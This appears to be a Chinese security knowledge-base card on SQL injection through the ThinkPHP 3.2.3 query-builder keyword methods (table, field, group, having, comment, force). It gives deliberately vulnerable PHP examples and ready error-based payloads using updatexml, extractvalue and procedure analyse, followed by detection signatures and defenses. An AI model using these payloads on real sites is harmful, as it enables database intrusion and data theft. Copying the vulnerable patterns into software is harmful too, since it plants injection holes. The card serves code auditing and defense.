---
id: web-generic-sqli-thinkphp32-query-builder-keyword-methods-injection
title: ThinkPHP 3.2.3 查询构造器关键字方法注入：table/field/alias/join/union/group/having/comment/force 参数直接拼 SQL
type: scenario
domain: web
path: web/generic/sqli
technique: thinkphp32-query-builder-keyword-method-sqli
tags:
- php
- thinkphp
- thinkphp3
- sqli
- query-builder
- code-audit
- error-based
cve: []
severity: critical
confidence: high
status: verified
created: '2026-11-17'
updated: '2026-11-17'
verification:
  verified_by: verifier-V930
  verified_at: '2026-11-17T22:14:01+08:00'
  notes: 已对照原文与关键图核对：table/field/group/having 报错 SQL（图13/14/16/17）与卡片 PoC 一致，comment/force 正常拼接 SQL（图19/20）及 payload 与原文一致；修正 USE INDEX→FORCE INDEX，并注明 alias/join/union 原文仅给审计正则无 PoC 截图；与 where['raw'] 卡、order 数组键值卡非同链，dedup_review 成立；未复跑
url: /docs/web/generic/sqli/web-generic-sqli-thinkphp32-query-builder-keyword-methods-injection/
draft: false
kb_aliases:
- ThinkPHP table 注入
- ThinkPHP field 注入
- ThinkPHP group/having 注入
- ThinkPHP comment 注入
- ThinkPHP force 索引注入
- TP3 查询构造器注入面
- alias/join/union 注入
---

## 一句话结论

ThinkPHP 3.2.3 的查询构造器把 `table()`、`field()`、`alias()`、`join()`、`union()`、`group()`、`having()`、`comment()`、`force()` 等方法的参数当作 SQL 关键字/片段直接拼接生成 SQL，不做转义或引号包裹；业务代码只要把这些参数接到 `I()`/`$_GET` 等用户输入上，就会产生报错/联合 SQL 注入。这是代码审计时需逐方法排查的一整类 sink。

## 原理

- ThinkPHP 3.x 的 Model/Db 查询构造器在最终 `buildSelectSql`/`parseSql` 阶段，把各子句方法保存的片段按固定模板拼成 SQL；`where` 的值会走 `parseValue`（数字/引号处理），但这些**关键字方法**的参数被直接视为 SQL 词法片段：表名、字段列表与别名、JOIN/UNION 子句、GROUP BY/HAVING 表达式、注释、强制索引名，都没有参数化的概念。
- 一旦用户输入进入这些参数，攻击者用 `updatexml`/`extractvalue` 报错函数或注释符即可注入并回显数据；`table`/`field`/`join`/`union` 位于 SELECT 主体，`force` 位于表名后的 `FORCE INDEX ( ... )` 部分，`comment` 位于语句末尾注释处。
- 原文在 ThinkPHP 3.2.3 本地环境复现：table/field/group/having 给出 `XPATH syntax error: '~root@localhost~'` 报错截图（SQL 中可见参数被原样拼接、未转义）；comment/force 展示正常拼接后的 SQL（`LIMIT 1 /* test */`、`FORCE INDEX ( userid )`）并给出注入 payload（comment 注明在 MySQL 5.5 下成功）；alias/join/union 仅给出审计正则与"可控即可注入"的判断，无 PoC 截图。

## 触发条件

- ThinkPHP 3.x（原文复现 3.2.3）业务代码把请求参数直接传给上述构造器方法，例如 `M()->table(I('tab'))`、`M('users')->field(array('id','username'=>I('name')))`、`->group(I('uname'))`、`->having(I('having'))`、`->comment(I('comment'))`、`->force(I('f'))`。
- 数据库把报错信息回显到页面/调试输出（或可盲注）；MySQL 下 `updatexml/extractvalue` 可用。

## 利用步骤

1. 代码审计全文搜索 sink：`->table(`、`->field(`、`->alias(`、`->join(`、`->union(`、`->order(`、`->group(`、`->having(`、`->comment(`、`->force(`，并回溯参数是否来自 `I()`/`$_GET`/`$_POST`；alias/join/union 可用正则 `->(alias|join|union)\((\$|I)` 粗筛。
2. 按方法构造闭合与报错函数：
   - table：`?tab=users where 1=1 and 1=updatexml(1,concat(0x7e,user(),0x7e),1)%23` → `SELECT * FROM users where 1=1 and 1=updatexml(...)# WHERE ( 1=1 ) LIMIT 1`
   - field 数组：`?name=uname from users where 1=1 and 1=updatexml(1,concat(0x7e,user(),0x7e),1)%23` → ``SELECT `id`,`username` AS uname from users where ... # FROM `users` ``
   - group：`?uname=(1=updatexml(1,concat(0x7e,user(),0x7e),1))` → `GROUP BY (1=updatexml(...))`
   - having：`?uname=username&having=(1=updatexml(1,concat(0x7e,user(),0x7e),1))` → `GROUP BY username HAVING (1=updatexml(...))`
   - comment：先正常传值观察 `LIMIT 1 /* test */`，再注入 `*/ procedure analyse(extractvalue(rand(),concat(0x7e,user())),2)%23`（原文在 MySQL 5.5 下成功）
   - force：`?f=) procedure analyse(extractvalue(rand(),concat(0x7e,user())),2)%23`
3. 回显报文或盲注外带；写文件/联合查询视闭合位置继续构造。

## PoC

```php
// 可控写法示例（漏洞成因）
$data = M()->table(I('tab'))->where('1=1')->find();
$data = M('users')->field(array('id','username'=>I('name')))->select();
$data = M('users')->field('id,username')->group(I('uname'))->having(I('having'))->select();
$data = M('users')->comment(I('comment'))->where('1=1')->find();
$data = M('users')->force(I('f'))->select();
```

```text
?tab=users where 1=1 and 1=updatexml(1,concat(0x7e,user(),0x7e),1)%23
?name=uname from users where 1=1 and 1=updatexml(1,concat(0x7e,user(),0x7e),1)%23
?uname=(1=updatexml(1,concat(0x7e,user(),0x7e),1))
?uname=username&having=(1=updatexml(1,concat(0x7e,user(),0x7e),1))
?comment=*/ procedure analyse(extractvalue(rand(),concat(0x7e,user())),2)%23
?f=) procedure analyse(extractvalue(rand(),concat(0x7e,user())),2)%23
```

## 变体与关联

- `order()` 数组键值拼接已有卡：[[web-generic-sqli-thinkphp3-order-array-key-value-injection]]；`where` 字符串拼接/`exp` 表达式数组/`_string` 特殊键分别见 [[web-generic-sqli-thinkphp-db-where-string-concat-put-id-username]]、[[web-generic-sqli-thinkphp-where-exp-array-injection]]、[[web-generic-sqli-thinkphp3-parsewhere-special-key-injection]]。
- `query()/execute()` 原生 SQL 直用是同类根源的完全可控版本；聚合方法与 `setInc` 参数注入见 [[web-generic-sqli-thinkphp32-aggregate-setinc-param-injection]]。
- 边界：参数被白名单/正则校验、Db 层升级为参数化绑定、报错关闭且无法盲注时利用受限。

## 检测与防御

- 代码审计以 sink 清单方式排查上述构造器方法，确认所有参数不来自请求；业务上表名/字段名用白名单映射，禁止直接把用户输入当 SQL 标识符。
- 检测：请求参数中出现 `updatexml(`、`extractvalue(`、`procedure analyse`、`%23`、`/*` 等特征，且 SQL 报错日志里出现 `FROM <用户输入>`、`GROUP BY <用户输入>`、`HAVING <用户输入>`、`/* <用户输入>` 等拼接痕迹。
- 防御：升级 ThinkPHP 并避免把请求参数传给任何构造器关键字方法；开启数据库错误信息屏蔽。
